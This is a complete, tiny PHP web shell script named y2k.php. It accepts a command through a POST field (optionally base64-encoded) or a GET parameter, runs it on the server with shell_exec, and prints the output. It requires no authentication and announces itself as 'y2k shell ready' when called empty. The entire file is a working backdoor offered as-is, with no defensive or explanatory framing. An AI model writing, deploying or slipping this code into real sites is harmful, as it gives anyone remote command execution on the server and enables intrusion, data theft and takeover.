<?php
// y2k.php - minimal PHP shell: base64 cmd in, output out.
// accepts POST text=<b64 cmd>  or GET ?cmd=
header('Content-Type: text/plain; charset=utf-8');
$cmd = '';
if (isset($_POST['text'])) {
    $cmd = base64_decode((string)$_POST['text'], true) ?: (string)$_POST['text'];
} elseif (isset($_GET['cmd'])) {
    $cmd = (string)$_GET['cmd'];
}
if ($cmd === '') { http_response_code(200); echo "y2k shell ready\n"; exit; }
echo "[y2k]\n";
echo @shell_exec($cmd . ' 2>&1') ?? '';
